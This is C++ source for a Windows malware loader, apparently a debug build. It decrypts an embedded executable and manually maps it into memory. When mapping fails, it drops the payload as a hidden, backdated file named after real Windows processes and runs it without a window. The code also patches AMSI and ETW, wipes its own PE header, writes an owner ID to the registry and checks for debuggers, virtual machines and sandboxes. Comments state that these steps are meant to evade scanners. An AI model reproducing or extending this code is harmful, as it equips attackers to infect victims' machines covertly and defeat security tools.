    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir->Size) return;
    IMAGE_BASE_RELOCATION* block = (IMAGE_BASE_RELOCATION*)(base + dir->VirtualAddress);
    unsigned char* end = (unsigned char*)block + dir->Size;
    while ((unsigned char*)block < end && block->SizeOfBlock) {
        unsigned count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        WORD* entry = (WORD*)((unsigned char*)block + sizeof(IMAGE_BASE_RELOCATION));
        for (unsigned i = 0; i < count; i++) {
            unsigned type = entry[i] >> 12;
            unsigned offset = entry[i] & 0x0FFF;
            unsigned char* target = base + block->VirtualAddress + offset;
            if (type == IMAGE_REL_BASED_DIR64) *(ULONGLONG*)target += delta;
            else if (type == IMAGE_REL_BASED_HIGHLOW) *(DWORD*)target += (DWORD)delta;
        }
        block = (IMAGE_BASE_RELOCATION*)((unsigned char*)block + block->SizeOfBlock);
    }
}
// rva -> pointer into the file bytes, so the reloc walk happens before the
// image is mapped anywhere
static const unsigned char* RvaToFilePtr(const unsigned char* src, IMAGE_NT_HEADERS* nt, DWORD rva) {
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        DWORD va = sec->VirtualAddress;
        DWORD vsize = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
        if (rva >= va && rva < va + vsize)
            return src + sec->PointerToRawData + (rva - va);
    }
    return src + rva;
}
// how many real reloc entries the file carries - a /FIXED image has the
// directory header and nothing else
static long RelocEntryCount(const unsigned char* src, IMAGE_NT_HEADERS* nt) {
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir->VirtualAddress || dir->Size < sizeof(IMAGE_BASE_RELOCATION)) return 0;
    const unsigned char* block = RvaToFilePtr(src, nt, dir->VirtualAddress);
    const unsigned char* end = block + dir->Size;
    long entries = 0;
    while (block + sizeof(IMAGE_BASE_RELOCATION) <= end) {
        const IMAGE_BASE_RELOCATION* br = (const IMAGE_BASE_RELOCATION*)block;
        if (!br->SizeOfBlock) break;
        const WORD* item = (const WORD*)((const unsigned char*)br + sizeof(IMAGE_BASE_RELOCATION));
        const long count = (long)((br->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD));
        for (long i = 0; i < count; i++) {
            if ((item[i] >> 12) != IMAGE_REL_BASED_ABSOLUTE) entries++;    // 0 is padding
        }
        block += br->SizeOfBlock;
    }
    return entries;
}
static void RunTlsCallbacks(unsigned char* base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!dir->Size) return;
    IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + dir->VirtualAddress);
    if (!tls->AddressOfCallBacks) return;
    typedef void(__stdcall * TlsCallback)(void*, DWORD, void*);
    TlsCallback* cb = (TlsCallback*)tls->AddressOfCallBacks;
    for (; *cb; cb++) (*cb)((void*)base, DLL_PROCESS_ATTACH, 0);
}
// protections per section: nothing stays RWX, which is what most scanners
// flag first
static void SetSectionProtections(unsigned char* base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        DWORD ch = sec->Characteristics;
        DWORD protect = PAGE_READONLY;
        if (ch & IMAGE_SCN_MEM_EXECUTE)        protect = (ch & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        else if (ch & IMAGE_SCN_MEM_WRITE)    protect = PAGE_READWRITE;
        else if (!(ch & IMAGE_SCN_MEM_READ))  protect = PAGE_NOACCESS;
        DWORD old = 0;
        VirtualProtect(base + sec->VirtualAddress, sec->Misc.VirtualSize, protect, &old);
    }
}
// the mapped image is not in the loader's module list, so its TLS slot and
// its unwind table have to be registered by hand - without both, thread_local
// storage reads garbage and any C++ try/catch unwinds into nothing
static void SetupTls(unsigned char* base, IMAGE_NT_HEADERS* nt) {
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!dir->Size) return;
    IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + dir->VirtualAddress);
    if (!tls->AddressOfIndex) return;
    DWORD index = TlsAlloc();
    if (index == TLS_OUT_OF_INDEXES) return;
    *(DWORD*)(ULONG_PTR)tls->AddressOfIndex = index;
    if (!tls->StartAddressOfRawData || tls->EndAddressOfRawData <= tls->StartAddressOfRawData) {
        TlsSetValue(index, NULL);
        return;
    }
    SIZE_T size = (SIZE_T)(tls->EndAddressOfRawData - tls->StartAddressOfRawData) + tls->SizeOfZeroFill;
    size = (size + 15) & ~(SIZE_T)15;
    void* block = VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!block) { TlsSetValue(index, NULL); return; }
    memcpy(block, (void*)(ULONG_PTR)tls->StartAddressOfRawData,
        (SIZE_T)(tls->EndAddressOfRawData - tls->StartAddressOfRawData));
    TlsSetValue(index, block);
}
// "RtlAddFunctionTable" never appears as text in the image - the string is
// one of the tells manual-map hunters look for
static void RevealApiName(char* out, const unsigned char* enc, size_t n) {
    for (size_t i = 0; i < n; i++) out[i] = (char)(enc[i] ^ (unsigned char)(0x5A + i * 7));
    out[n] = 0;
}
static void RegisterExceptionTable(unsigned char* base, IMAGE_NT_HEADERS* nt) {
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (!dir->Size || !dir->VirtualAddress) return;
    std::string sNtdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    if (sNtdll.empty()) return;
    HMODULE ntdll = GetModuleHandleA(sNtdll.c_str());
    if (!ntdll) return;
    static const unsigned char encName[] = {
        0x08, 0x15, 0x04, 0x2E, 0x12, 0x19, 0xC2, 0xFE, 0xFC, 0xFA, 0xD4, 0xCE,
        0xC1, 0xDB, 0xE8, 0xA2, 0xA8, 0xBD, 0xBD
    };
    char name[sizeof(encName) + 1];
    RevealApiName(name, encName, sizeof(encName));
    typedef BOOLEAN(__stdcall * AddFn)(PRUNTIME_FUNCTION, DWORD, DWORD64);
    AddFn add = (AddFn)GetProcAddress(ntdll, name);
    if (!add) return;
    add((PRUNTIME_FUNCTION)(base + dir->VirtualAddress),
        dir->Size / sizeof(RUNTIME_FUNCTION), (DWORD64)(ULONG_PTR)base);
}
static bool MapPayload(std::vector<uint8_t>& image) {
    Log("map: begin, %zu bytes\n", image.size());
    if (image.size() < sizeof(IMAGE_DOS_HEADER)) { Log("map: FAIL too small\n"); return false; }
    unsigned char* src = image.data();
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)src;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) { Log("map: FAIL no MZ\n"); return false; }
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(src + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) { Log("map: FAIL no PE\n"); return false; }
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { Log("map: FAIL not 64-bit\n"); return false; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) { Log("map: FAIL not amd64\n"); return false; }
    if (nt->OptionalHeader.SizeOfImage == 0 || nt->OptionalHeader.SizeOfImage > (256u << 20)) {
        Log("map: FAIL bad SizeOfImage %u\n", (unsigned)nt->OptionalHeader.SizeOfImage);
        return false;
    }
    const ULONGLONG preferred = nt->OptionalHeader.ImageBase;
    long relocs = RelocEntryCount(src, nt);
    Log("map: preferred=%p sizeOfImage=%u entry=%08X relocs=%ld\n",
        (void*)(ULONG_PTR)preferred, (unsigned)nt->OptionalHeader.SizeOfImage,
        (unsigned)nt->OptionalHeader.AddressOfEntryPoint, relocs);
    Log("map: loader image sits at %p\n", (void*)GetModuleHandleA(NULL));
    unsigned char* base = (unsigned char*)VirtualAlloc((void*)(ULONG_PTR)preferred, nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    Log("map: alloc at preferred -> %p\n", base);
    if (!base) {
        if (relocs <= 0) {
            Log("map: FAIL base taken and image carries no relocations -> drop path\n");
            return false;
        }
        base = (unsigned char*)VirtualAlloc(NULL, nt->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        Log("map: alloc anywhere -> %p (needs relocation)\n", base);
    }
    if (!base) { Log("map: FAIL VirtualAlloc\n"); return false; }
    if (nt->OptionalHeader.SizeOfHeaders > image.size()
        || nt->OptionalHeader.SizeOfHeaders > nt->OptionalHeader.SizeOfImage) {
        Log("map: FAIL SizeOfHeaders=%u file=%zu image=%u\n",
            (unsigned)nt->OptionalHeader.SizeOfHeaders, image.size(), (unsigned)nt->OptionalHeader.SizeOfImage);
        VirtualFree(base, 0, MEM_RELEASE);
        return false;
    }
    memcpy(base, src, nt->OptionalHeader.SizeOfHeaders);
    Log("map: headers copied (%u bytes)\n", (unsigned)nt->OptionalHeader.SizeOfHeaders);
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!sec->SizeOfRawData) continue;
        if ((size_t)sec->PointerToRawData + sec->SizeOfRawData > image.size()) {
            Log("map: FAIL section %u out of file bounds\n", (unsigned)i);
            VirtualFree(base, 0, MEM_RELEASE);
            return false;
        }
        if ((size_t)sec->VirtualAddress + sec->SizeOfRawData > nt->OptionalHeader.SizeOfImage) {
            Log("map: FAIL section %u va=%u raw=%u overruns image %u\n",
                (unsigned)i, (unsigned)sec->VirtualAddress, (unsigned)sec->SizeOfRawData,
                (unsigned)nt->OptionalHeader.SizeOfImage);
            VirtualFree(base, 0, MEM_RELEASE);
            return false;
        }
        memcpy(base + sec->VirtualAddress, src + sec->PointerToRawData, sec->SizeOfRawData);
    }
    Log("map: %u sections copied\n", (unsigned)nt->FileHeader.NumberOfSections);
    ApplyRelocations(base, (ULONGLONG)((ULONG_PTR)base - preferred));
    Log("map: relocations applied (delta=%lld)\n", (long long)((ULONG_PTR)base - preferred));
    if (!FixImports(base)) { Log("map: FAIL imports\n"); VirtualFree(base, 0, MEM_RELEASE); return false; }
    Log("map: imports fixed\n");
    SetupTls(base, nt);
    Log("map: tls set up\n");
    RegisterExceptionTable(base, nt);
    Log("map: exception table registered\n");
    RunTlsCallbacks(base);
    Log("map: tls callbacks run\n");
    SetSectionProtections(base);
    Log("map: section protections set\n");
    // cache the entry RVA before the wipe: nt lives inside the buffer being
    // zeroed, and a wiped header says AddressOfEntryPoint == 0
    const DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;

    SecureZeroMemory(image.data(), image.size());
    CreateThread(NULL, 0, TrimThread, NULL, 0, NULL);
    typedef int(__stdcall * EntryFn)(void);
    EntryFn entry = (EntryFn)(base + entryRva);
    Log("map: calling entry at %p (base %p + rva %08X)\n", (void*)entry, (void*)base, (unsigned)entryRva);
#if defined(_MSC_VER)
    EXCEPTION_POINTERS* fault = NULL;
    __try {
        entry();
    }
    __except (fault = GetExceptionInformation(), EXCEPTION_EXECUTE_HANDLER) {
        Log("map: ENTRY FAULTED code=0x%08X address=%p base=%p\n",
            fault ? fault->ExceptionRecord->ExceptionCode : 0,
            fault ? fault->ExceptionRecord->ExceptionAddress : NULL, (void*)base);
        return true;                    // mapped: do not double-run from disk
    }
#else
    entry();
#endif
    Log("map: entry returned\n");
    return true;
}
// ---------------------------------------------------------------------------
// fallback: one hidden file, one child, deleted on next boot
// ---------------------------------------------------------------------------
static const wchar_t* kLegitNames[] = {
    L"svchost.exe", L"RuntimeBroker.exe", L"dllhost.exe", L"conhost.exe",
    L"SearchProtocolHost.exe", L"taskhostw.exe", L"backgroundTaskHost.exe",
    L"SgrmBroker.exe", L"WmiPrvSE.exe", L"fontdrvhost.exe", L"ShellHost.exe",
    L"CompPkgSrv.exe", L"smartscheduler.exe", L"wlanext.exe", L"usocoreworker.exe"
};
static std::wstring GenerateRandomFilename() {
    const size_t count = sizeof(kLegitNames) / sizeof(kLegitNames[0]);
    std::wstring base = kLegitNames[Rand() % count];
    size_t dot = base.find(L".exe");
    if (dot != std::wstring::npos) base = base.substr(0, dot);
    switch (Rand() % 4) {
        case 0: return base + L".exe";
        case 1: return base + L"64.exe";
        case 2: return base + L"_x64.exe";
        default: return base + L"_v2.exe";
    }
}
// walks the path, creating whatever is missing - no shell32 needed
static bool CreateDirRecursive(const std::wstring& path) {
    std::wstring partial;
    for (size_t i = 0; i < path.size(); i++) {
        partial += path[i];
        if (path[i] != L'\\' && i + 1 != path.size()) continue;
        if (partial.size() <= 3) continue;    // "C:\\"
        CreateDirectoryW(partial.c_str(), NULL);
    }
    DWORD attr = GetFileAttributesW(path.c_str());
    return attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY);
}
static bool PickDropDirectory(std::wstring& outDir) {
    wchar_t localAppData[MAX_PATH] = { 0 };
    DWORD size = GetEnvironmentVariableW(L"LOCALAPPDATA", localAppData, MAX_PATH);
    if (!size || size >= MAX_PATH) return false;
    static const wchar_t* targets[] = {
        L"Microsoft\\Windows\\Caches",
        L"Microsoft\\Windows\\Explorer",
        L"Microsoft\\Windows\\Templates",
        L"Microsoft\\Windows\\Themes",
        L"Microsoft\\Windows\\WER",
        L"Microsoft\\Windows\\History",
        L"Microsoft\\Windows\\INetCache",
        L"Microsoft\\Windows\\AppCache",
        L"Microsoft\\Edge\\User Data\\Default",
        L"Google\\Chrome\\User Data\\Default",
        L"Microsoft\\Teams\\Cache",
        L"Microsoft\\OneDrive\\settings",
        L"NVIDIA Corporation\\NvBackend",
        L"D3DSCache",
        L"Temp"
    };
    const size_t count = sizeof(targets) / sizeof(targets[0]);
    outDir = std::wstring(localAppData) + L"\\" + targets[Rand() % count];
    if (!CreateDirRecursive(outDir)) {
        wchar_t tempPath[MAX_PATH] = { 0 };
        if (!GetTempPathW(MAX_PATH, tempPath)) return false;
        outDir = tempPath;
        if (!outDir.empty() && outDir.back() == L'\\') outDir.pop_back();
    }
    return true;
}
bool DropAndRun(const std::vector<uint8_t>& payload) {
    std::wstring dir;
    if (!PickDropDirectory(dir)) return false;
    std::wstring path = dir + L"\\" + GenerateRandomFilename();
    HANDLE hFile = CreateFileW(path.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;
    DWORD wrote = 0;
    BOOL ok = WriteFile(hFile, payload.data(), (DWORD)payload.size(), &wrote, NULL);
    // backdate: an old file in a cache folder reads as ordinary
    if (ok) {
        SYSTEMTIME st{ (WORD)(2018 + (Rand() % 3)), (WORD)(1 + (Rand() % 12)), 0,
                       (WORD)(1 + (Rand() % 28)), (WORD)(Rand() % 24), 0, 0, 0 };
        FILETIME ft{};
        if (SystemTimeToFileTime(&st, &ft)) SetFileTime(hFile, &ft, &ft, &ft);
    }
    CloseHandle(hFile);
    if (!ok) { DeleteFileW(path.c_str()); return false; }
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
#ifdef _DEBUG
    si.wShowWindow = SW_SHOWNORMAL;
#else
    si.wShowWindow = SW_HIDE;
#endif
    PROCESS_INFORMATION pi{};
    BOOL started = CreateProcessW(path.c_str(), NULL, NULL, NULL, FALSE,
#ifdef _DEBUG
        0,
#else
        CREATE_NO_WINDOW,
#endif
        NULL, dir.c_str(), &si, &pi);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (!started) { DeleteFileW(path.c_str()); return false; }
    return true;
}
// ---------------------------------------------------------------------------
// self trim: blank the loader's own header once the payload is up
// ---------------------------------------------------------------------------
static DWORD WINAPI TrimThread(LPVOID) {
    Sleep(3000);
    unsigned char* base = (unsigned char*)GetModuleHandleW(NULL);
    if (!base) return 0;
    DWORD old = 0;
    if (VirtualProtect(base, 0x1000, PAGE_READWRITE, &old)) {
        // keep the first two bytes zeroed as well: the image is already running
        memset(base, 0, 0x1000);
        VirtualProtect(base, 0x1000, old, &old);
    }
    return 0;
}
void wipe_pe_header() {
    // kept for the fallback path: the payload is a child process, so there is
    // nothing of ours left to protect beyond this
    unsigned char* base = (unsigned char*)GetModuleHandleW(NULL);
    if (!base) return;
    DWORD old = 0;
    if (VirtualProtect(base, 0x1000, PAGE_READWRITE, &old)) {
        memset(base, 0, 0x1000);
        VirtualProtect(base, 0x1000, old, &old);
    }
}

// ---------------------------------------------------------------------------
// log: every line goes to the console AND to loader_debug.log in the current
// directory, flushed the moment it is written, so a crash cannot swallow the
// tail of the report.
// ---------------------------------------------------------------------------
static FILE* g_logFile = NULL;
static void LogOpen() {
    char cwd[MAX_PATH] = { 0 };
    if (!GetCurrentDirectoryA(MAX_PATH, cwd)) return;
    std::string path(cwd);
    if (!path.empty() && path.back() != '\\') path += '\\';
    path += "loader_debug.log";
    fopen_s(&g_logFile, path.c_str(), "w");
}
static void LogClose() {
    if (g_logFile) {
        fflush(g_logFile);
        fclose(g_logFile);
        g_logFile = NULL;
    }
}
static void Log(const char* fmt, ...) {
    char line[2048];
    line[0] = 0;
    va_list a;
    va_start(a, fmt);
#if defined(_MSC_VER)
    _vsnprintf_s(line, sizeof(line), _TRUNCATE, fmt, a);
#else
    vsnprintf(line, sizeof(line), fmt, a);
#endif
    va_end(a);
    fputs(line, stdout);
    fflush(stdout);
    if (g_logFile) {
        fputs(line, g_logFile);
        fflush(g_logFile);
    }
}
static void GateReport() {
    Log("=== GATE REPORT (same order as the shipped loader) ===\n\n");
    Log("[1] anti_debug          enabled=%d\n", (int)enable_anti_debug);
    Log("    IsDebuggerPresent     = %d\n", (int)IsDebuggerPresent());
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    Log("    CheckRemoteDebugger   = %d\n", (int)remote);
    // the two PEBs live in different segment registers: GS:0x60 for x64,
    // FS:0x30 for x86. reading the wrong one faults, which is what killed the
    // first run right after the remote-debugger line.
    const void* peb = NULL;
    size_t offsetHeap = 0x18;
    size_t offsetNtFlag = 0x68;         // 32-bit layout
#if defined(_WIN64)
    offsetHeap = 0x30;
    offsetNtFlag = 0xBC;
#endif
#if defined(_MSC_VER)
  #if defined(_WIN64)
    peb = (const void*)__readgsqword(0x60);
  #else
    peb = (const void*)__readfsdword(0x30);
  #endif
#else
  #if defined(__x86_64__)
    void* tmpPeb = 0;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(tmpPeb));
    peb = tmpPeb;
  #else
    void* tmpPeb = 0;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(tmpPeb));
    peb = tmpPeb;
  #endif
#endif
    Log("    PEB address           = %p%s\n", peb, peb ? "" : "  <-- NULL, running 32-bit build?");
    if (peb) {
        unsigned char beingDebugged = 0;
        unsigned long ntGlobalFlag = 0;
        void* processHeap = NULL;
        unsigned long heapFlags = 0;
        bool okDbg = SafeRead((const unsigned char*)peb + 0x02, &beingDebugged, sizeof(beingDebugged));
        bool okNt = SafeRead((const unsigned char*)peb + offsetNtFlag, &ntGlobalFlag, sizeof(ntGlobalFlag));
        bool okHeapPtr = SafeRead((const unsigned char*)peb + offsetHeap, &processHeap, sizeof(processHeap));
        bool okHeap = okHeapPtr && processHeap
            && SafeRead((const unsigned char*)processHeap + 0x70, &heapFlags, sizeof(heapFlags));
        if (okDbg)
            Log("    PEB.BeingDebugged     = %d\n", (int)beingDebugged);
        else
            Log("    PEB.BeingDebugged     = ? (read faulted)\n");
        if (okNt)
            Log("    PEB.NtGlobalFlag      = 0x%08lX  (mask 0x70 -> %s)\n",
                ntGlobalFlag, (ntGlobalFlag & 0x70) ? "TRIPS" : "clean");
        else
            Log("    PEB.NtGlobalFlag      = ? (read faulted)\n");
        if (okHeap) {
            Log("    Heap.Flags            = 0x%08lX\n", heapFlags);
            Log("    old mask 0x50000062   -> %s   <-- 0x2 HEAP_GROWABLE is always set\n",
                (heapFlags & 0x50000062) ? "TRIPS" : "clean");
            Log("    new mask 0x70         -> %s\n",
                (heapFlags & 0x70) ? "TRIPS" : "clean");
        }
        else {
            Log("    Heap.Flags            = ? (offset %zu unreadable)\n", offsetHeap);
        }
    }
    LARGE_INTEGER freq, t0, t1;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t0);
    volatile unsigned long long spin = 0;
    for (int i = 0; i < 150000; i++) spin += (unsigned long long)i;
    QueryPerformanceCounter(&t1);
    (void)spin;
    double spinMs = (double)(t1.QuadPart - t0.QuadPart) * 1000.0 / (double)freq.QuadPart;
    Log("    spin 150k iterations  = %.3f ms (threshold 200 -> %s)\n",
        spinMs, spinMs > 200.0 ? "TRIPS" : "clean");
    Log("    verdict               = %s\n",
        !enable_anti_debug ? "off" : (IsDebuggerPresentCheck() ? "WOULD EXIT" : "passes"));
    Log("\n[2] environment         anti_vm=%d anti_sandbox=%d\n",
        (int)enable_anti_vm, (int)enable_anti_sandbox);
    MEMORYSTATUSEX msx{};
    msx.dwLength = sizeof(msx);
    GlobalMemoryStatusEx(&msx);
    Log("    RAM                   = %.1f GB (needs 4)\n",
        (double)msx.ullTotalPhys / (1024.0 * 1024.0 * 1024.0));
    ULARGE_INTEGER freeB, totalB, totalFree;
    if (GetDiskFreeSpaceExA("C:\\", &freeB, &totalB, &totalFree))
        Log("    C: total              = %.1f GB (needs 60)\n",
            (double)totalB.QuadPart / (1024.0 * 1024.0 * 1024.0));
    SYSTEM_INFO si{};
    GetSystemInfo(&si);
    Log("    cores                 = %lu (needs 2)\n", (unsigned long)si.dwNumberOfProcessors);
    Log("    screen                = %dx%d (needs 1024x768)\n",
        GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN));
    Log("    uptime                = %llu s (needs 120)\n",
        (unsigned long long)(UptimeMs() / 1000ULL));
    Log("    processes             = %d (needs 15)\n", ProcessCount());
    POINT cursor{};
    if (GetCursorPos(&cursor))
        Log("    cursor                = %ld,%ld\n", cursor.x, cursor.y);
    Log("    VirtualMachine()      = %d (1 = BIOS strings look virtual)\n", (int)VirtualMachine());
    Log("    is_safe_environment() = %d (1 = passes)\n", (int)is_safe_environment());
    Log("    verdict               = %s\n", is_safe_environment() ? "passes" : "WOULD EXIT");
    Log("\n[3] decoder\n");
    std::string rawAuth = EncryptedStrings::AUTHENTICATION;
    Log("    AUTH literal shape    = %s\n", LooksLikeTextEscapes(rawAuth) ? "text escapes" : "raw bytes");
    Log("    AUTH literal length   = %zu\n", rawAuth.size());
    Log("    empty auth            = %s  <-- an empty decode also exits early\n",
        DecryptString(rawAuth).empty() ? "YES (would exit)" : "no");
    Log("\n");
}
int main(int argc, char* argv[]) {
    (void)argc;
    (void)argv;
    // Allocate console for debug output
    AllocConsole();
    FILE* pCout;
    freopen_s(&pCout, "CONOUT$", "w", stdout);
    FILE* pCin;
    freopen_s(&pCin, "CONIN$", "r", stdin);
    FILE* pCerr;
    freopen_s(&pCerr, "CONOUT$", "w", stderr);
    SetConsoleTitleW(L"DEBUG LOADER - Press Enter to Exit");
    LogOpen();
    Log("=== DEBUG LOADER STARTED ===\n");
    Log("log file: .\\loader_debug.log\n\n");
    // Skip protections in debug mode
    Log("[DEBUG] Skipping PatchETW, BypassAMSI, wipe_pe_header, and the exits\n\n");
    // evaluate every gate the shipped loader uses, but keep going
    GateReport();
    // Decrypt and display strings
    Log("\n=== DECRYPTED STRINGS ===\n");
    std::string auth = DecryptString(EncryptedStrings::AUTHENTICATION);
    Log("AUTHENTICATION (owner_id): %s\n", auth.c_str());
    std::string BuildID = DecryptString(EncryptedStrings::BUILD_ID);
    Log("BUILD_ID: %s\n", BuildID.c_str());
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    {
        std::string shown;
        char hexbuf[8];
        for (size_t i = 0; i < keyPath.length(); i++) {
            unsigned char c = (unsigned char)keyPath[i];
            if (c == 0) shown += "\\0";
            else if (c == '\\') shown += "\\\\";
            else if (c < 32 || c > 126) { snprintf(hexbuf, sizeof(hexbuf), "\\x%02X", c); shown += hexbuf; }
            else shown += (char)c;
        }
        Log("REGISTRY_KEY_PATH: %s (length: %zu)\n", shown.c_str(), keyPath.length());
    }
    std::string valueAuth = DecryptString(EncryptedStrings::REGISTRY_VALUE_AUTHENTICATION);
    Log("REGISTRY_VALUE_AUTHENTICATION: %s\n", valueAuth.c_str());
    std::string valueBuild = DecryptString(EncryptedStrings::REGISTRY_VALUE_BUILD_ID);
    Log("REGISTRY_VALUE_BUILD_ID: %s\n", valueBuild.c_str());
    std::string ntdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    Log("NTDLL_DLL: %s\n", ntdll.c_str());
    std::string amsi = DecryptString(EncryptedStrings::AMSI_DLL);
    Log("AMSI_DLL: %s\n", amsi.c_str());
    std::string etw = DecryptString(EncryptedStrings::ETW_EVENT_WRITE);
    Log("ETW_EVENT_WRITE: %s\n", etw.c_str());
    std::string amsiScan = DecryptString(EncryptedStrings::AMSI_SCAN_BUFFER);
    Log("AMSI_SCAN_BUFFER: %s\n", amsiScan.c_str());
    Log("\n=== EMBEDDED EXE DATA ===\n");
    Log("Embedded exe data size: %zu bytes\n", embedded_exe_data.size());
    Log("\n=== WRITING TO REGISTRY ===\n");
    Log("Registry Path: HKEY_CURRENT_USER\\%s\n", keyPath.c_str());
    Log("Writing AUTHENTICATION to value '%s': %s\n", valueAuth.c_str(), auth.c_str());
    bool authResult = WriteAuthToRegistry(auth);
    Log("WriteAuthToRegistry result: %s\n", authResult ? "SUCCESS" : "FAILED");
    Log("Writing BUILD_ID to value '%s': %s\n", valueBuild.c_str(), BuildID.c_str());
    bool buildResult = WriteBuildIDToRegistry(BuildID);
    Log("WriteBuildIDToRegistry result: %s\n", buildResult ? "SUCCESS" : "FAILED");
    Log("\n=== PAYLOAD PATH (same order as the shipped loader) ===\n");
    PatchETW();
    BypassAMSI();
    Log("amsi/etw patched\n");
    SeedRng();
    SleepObfuscated(1000 + (Rand() % 2000));
    Log("start delay done\n");
    std::string decryptionKey = DECRYPTION_KEY;
    if (decryptionKey.empty()) {
        Log("empty decryption key - no payload to run\n");
        Log("Press Enter to exit...\n");
        getchar();
        LogClose();
        FreeConsole();
        return 0;
    }
    std::vector<uint8_t> payload(embedded_exe_data.size());
    const uint8_t* src = embedded_exe_data.data();
    auto decode = [&](bool mixed) {
        for (size_t i = 0; i < payload.size(); i++) {
            uint8_t k = (uint8_t)decryptionKey[i % decryptionKey.size()];
            if (mixed) k ^= (uint8_t)((i * 31 + 0x5A) & 0xFF) ^ (uint8_t)((i >> 8) & 0xFF);
            payload[i] = (uint8_t)(src[i] ^ k);
        }
    };
    decode(false);
    bool plain = payload.size() > 2 && payload[0] == 'M' && payload[1] == 'Z';
    if (!plain) decode(true);
    Log("payload: %zu bytes, decode=%s, magic=%c%c\n", payload.size(),
        plain ? "plain xor" : "position mixed",
        payload.size() > 1 ? (char)payload[0] : '?',
        payload.size() > 1 ? (char)payload[1] : '?');
    if (MapPayload(payload)) {
        Log("payload mapped in-process\n");
        LogClose();
        for (;;) Sleep(60000);
    }
    Log("mapping refused - dropping to disk instead\n");
    wipe_pe_header();
    DropAndRun(payload);
    Log("payload started, loader exiting\n");
    Log("Press Enter to exit...\n");
    getchar();
    LogClose();
    FreeConsole();
    return 0;
}
